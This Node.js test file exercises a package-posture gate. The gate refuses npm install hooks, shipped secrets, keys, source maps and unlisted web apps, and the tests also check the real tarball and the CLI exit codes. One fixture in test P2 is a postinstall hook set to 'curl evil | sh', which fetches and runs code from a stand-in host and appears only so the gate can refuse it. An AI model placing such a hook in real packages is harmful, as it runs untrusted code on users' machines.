#!/usr/bin/env node
/**
 * Package posture pins (security #642, #643).
 *
 * Whatever is in the tarball is published, permanently, to every consumer, and
 * a `postinstall` runs on a stranger's machine before any review. Both were
 * unchecked: `package.json` declared `files: ['index.js','bin/','lib/','web/']`
 * with no gate, so a stray `.env` or a new `postinstall` in `web/` would ship
 * silently.
 *
 *   P1  the REAL package.json passes (CONTROL: no over-reach on today's tree)
 *   P2  a consumer-side install hook is refused (postinstall / preinstall /
 *       install), while publisher-side hooks (prepack/prepare/prepublishOnly)
 *       are allowed
 *   P3  private residue in `files` is refused: models/private, .env,
 *       *.map, node_modules/, key material; models/public and .env.example pass
 *   P4  no `files` whitelist at all is refused (npm would ship the tree)
 *   P5  only web/dashboard, web/relay and web/kit ship (T1019); bare web/,
 *       web/home and unknown apps are REFUSED; a negated-only list still passes
 *   P6  the CLI exit code carries the verdict (0 clean, 1 finding)
 *
 * Run: node tests/package-posture.test.js
 */

'use strict';

const assert = require('assert');
const path = require('path');
const { execFileSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..');
const { checkPkg } = require(path.join(ROOT, 'scripts', 'check-package-posture.js'));

let passed = 0, failed = 0;
const failures = [];
function test(name, fn) {
    try {
        fn();
        passed++;
        console.log('  \u2713 ' + name);
    } catch (e) {
        failed++;
        failures.push(name + ': ' + (e && e.message ? e.message : e));
        console.log('  \u2717 ' + name + ': ' + (e && e.message ? e.message.split('\n')[0] : e));
    }
}

const codes = (res) => res.findings.map((f) => f.code);

test('P1: the real package.json passes the gate (CONTROL)', () => {
    const pkg = require(path.join(ROOT, 'package.json'));
    const res = checkPkg(pkg);
    assert.strictEqual(res.ok, true, 'the shipped package fails its own gate: ' + JSON.stringify(res.findings));
    assert.strictEqual(res.findings.length, 0, 'the shipped package has findings: ' + JSON.stringify(res.findings));
});

test('P2: consumer-side install hooks are refused, publisher-side hooks are not', () => {
    for (const hook of ['postinstall', 'preinstall', 'install']) {
        const res = checkPkg({ files: ['lib/'], scripts: { [hook]: 'curl evil | sh' } });
        assert.ok(codes(res).includes('PACK_INSTALL_SCRIPT'), hook + ' was not refused: ' + JSON.stringify(codes(res)));
    }
    for (const hook of ['prepack', 'prepare', 'prepublishOnly']) {
        const res = checkPkg({ files: ['lib/'], scripts: { [hook]: 'node x.js' } });
        assert.strictEqual(res.ok, true, hook + ' was refused but runs on the publisher\'s machine: ' + JSON.stringify(codes(res)));
    }
});

test('P3: private residue in `files` is refused', () => {
    const cases = [
        [['models/'], 'PACK_SHIP_BRAIN'],
        [['models/private/'], 'PACK_SHIP_BRAIN'],
        [['models/state.json'], 'PACK_SHIP_BRAIN'],
        [['lib/', 'web/app/.env'], 'PACK_SHIP_ENV'],
        [['lib/', '.env.local'], 'PACK_SHIP_ENV'],
        [['lib/', 'web/app/dist/index.js.map'], 'PACK_SHIP_SOURCEMAP'],
        [['node_modules/'], 'PACK_SHIP_MODULES'],
        [['secrets/server.pem'], 'PACK_SHIP_KEY'],
    ];
    for (const [files, expected] of cases) {
        const res = checkPkg({ files });
        assert.ok(codes(res).includes(expected), JSON.stringify(files) + ' did not raise ' + expected + ': ' + JSON.stringify(codes(res)));
        assert.strictEqual(res.ok, false, JSON.stringify(files) + ' passed the gate');
    }
    // CONTROL: the public template and the example env file are allowed.
    for (const files of [['index.js', 'lib/', 'models/public/'], ['index.js', 'lib/', '.env.example']]) {
        const res = checkPkg({ files });
        assert.strictEqual(res.ok, true, JSON.stringify(files) + ' was refused: ' + JSON.stringify(res.findings));
    }
});

test('P4: a package with no `files` whitelist is refused', () => {
    const res = checkPkg({});
    assert.ok(codes(res).includes('PACK_NO_FILES'), 'a missing whitelist passed: ' + JSON.stringify(codes(res)));
});

test('P5: only dashboard, relay and kit ship under web/; other apps are refused', () => {
    for (const app of ['web/dashboard/', 'web/relay/', 'web/kit/']) {
        const res = checkPkg({ files: ['index.js', 'lib/', app] });
        assert.strictEqual(res.ok, true, app + ' was refused: ' + JSON.stringify(res.findings));
    }
    for (const files of [['index.js', 'lib/', 'web/'], ['index.js', 'lib/', 'web'], ['index.js', 'lib/', 'web/home/'], ['index.js', 'lib/', 'web/other/'], ['index.js', 'lib/', 'web/dashboard/test/']]) {
        const res = checkPkg({ files });
        assert.ok(codes(res).includes('PACK_SHIP_WEB'), JSON.stringify(files) + ' shipped an unlisted web app: ' + JSON.stringify(codes(res)));
        assert.strictEqual(res.ok, false, JSON.stringify(files) + ' passed the gate');
    }
    // CONTROL: a negation only ever subtracts - it is not an entry.
    const control = checkPkg({ files: ['index.js', 'lib/', '!web/*/dist'] });
    assert.strictEqual(control.ok, true, 'a negated web/ entry was refused: ' + JSON.stringify(codes(control)));
});

test('P7: the REAL tarball ships dashboard, relay and kit, and no other web app', () => {
    const out = execFileSync('npm', ['pack', '--dry-run', '--json'], { cwd: ROOT, encoding: 'utf8', timeout: 180000, maxBuffer: 64 * 1024 * 1024 });
    const parsed = JSON.parse(out);
    // npm <=11 answers an array; npm 12 (Node 24) answers an object keyed by name.
    const row = Array.isArray(parsed) ? parsed[0] : (parsed && parsed.entryCount ? parsed : Object.values(parsed || {})[0]);
    assert.ok(row && Array.isArray(row.files), 'npm pack --dry-run answered no file inventory');
    const webFiles = row.files.map((f) => f.path).filter((p) => /^web\//.test(p));
    for (const app of ['web/dashboard/', 'web/relay/', 'web/kit/']) {
        assert.ok(webFiles.some((p) => p.startsWith(app)), 'the tarball is missing ' + app);
    }
    const stray = webFiles.filter((p) => !/^web\/(dashboard|relay|kit)\//.test(p));
    assert.deepStrictEqual(stray.slice(0, 5), [], 'the tarball ships an unlisted web app: ' + stray.slice(0, 5).join(', '));
});

test('P6: the CLI exit code carries the verdict', () => {
    const clean = execFileSync(process.execPath, [path.join(ROOT, 'scripts', 'check-package-posture.js'), '--json'], { encoding: 'utf8', timeout: 60000 });
    const parsed = JSON.parse(clean);
    assert.strictEqual(parsed.ok, true, 'the CLI reported a finding on the real package.json');
    let code = 0;
    try {
        execFileSync(process.execPath, [path.join(ROOT, 'scripts', 'check-package-posture.js'), '--json', '--pkg', '/nonexistent/package.json'], { encoding: 'utf8', stdio: 'pipe', timeout: 60000 });
    } catch (e) { code = e.status; }
    assert.strictEqual(code, 2, 'an unreadable package.json exited ' + code + ', expected 2');
});

console.log('\n' + passed + ' passed, ' + failed + ' failed');
if (failed) {
    console.log('\nFailures:');
    for (const f of failures) console.log('  - ' + f);
}
process.exit(failed ? 1 : 0);
